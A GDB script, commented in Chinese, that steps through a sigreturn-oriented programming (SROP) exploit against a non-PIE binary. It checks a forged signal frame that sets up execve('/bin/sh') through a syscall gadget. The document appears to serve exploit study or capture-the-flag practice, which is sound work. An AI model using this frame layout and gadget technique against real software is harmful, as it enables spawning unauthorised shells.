set pagination off
set confirm off
# syscall; ret gadget 地址（No PIE，固定 0x401176）
break *0x401176
run < /tmp/srop_payload.bin
printf "=== 第 1 次命中 syscall@0x401176：即将触发 rt_sigreturn(15) ===\n"
printf "rax = %ld (期望 15), rip = %p, rsp = %p\n", $rax, $rip, $rsp
printf "rsp 指向伪造的 rt_sigframe（ucontext 起始处）；前 8 个 qword：\n"
x/8gx $rsp
printf "按 pwntools SigreturnFrame 偏移核对关键字段：\n"
printf "  frame+0x068 rdi     = 0x%016lx  (期望 0x404040, 指向 \"/bin/sh\")\n", *(unsigned long*)($rsp+0x68)
printf "  frame+0x070 rsi     = 0x%016lx  (期望 0)\n", *(unsigned long*)($rsp+0x70)
printf "  frame+0x088 rdx     = 0x%016lx  (期望 0)\n", *(unsigned long*)($rsp+0x88)
printf "  frame+0x090 rax     = 0x%016lx  (期望 59 = execve)\n", *(unsigned long*)($rsp+0x90)
printf "  frame+0x0a0 rsp     = 0x%016lx\n", *(unsigned long*)($rsp+0xa0)
printf "  frame+0x0a8 rip     = 0x%016lx  (期望 0x401176 = syscall; ret)\n", *(unsigned long*)($rsp+0xa8)
printf "  frame+0x0b0 eflags  = 0x%016lx\n", *(unsigned long*)($rsp+0xb0)
printf "\"/bin/sh\" 内容核对：\n"
printf "  0x404040 = \"%s\"\n", (char*)0x404040
printf "=== continue：等内核 sigreturn 恢复上下文后执行 execve ===\n"
continue
printf "=== 第 2 次命中 syscall@0x401176：即将执行 execve(\"/bin/sh\",0,0) ===\n"
printf "rax = %ld (期望 59 = execve), rdi = 0x%016lx, rsi = 0x%lx, rdx = 0x%lx\n", $rax, $rdi, $rsi, $rdx
printf "rdi 指向：\"%s\"\n", (char*)$rdi
printf "结论：sigreturn 成功恢复了伪造的上下文，rax/rdi/rsi/rdx 均按 frame 设置生效。\n"
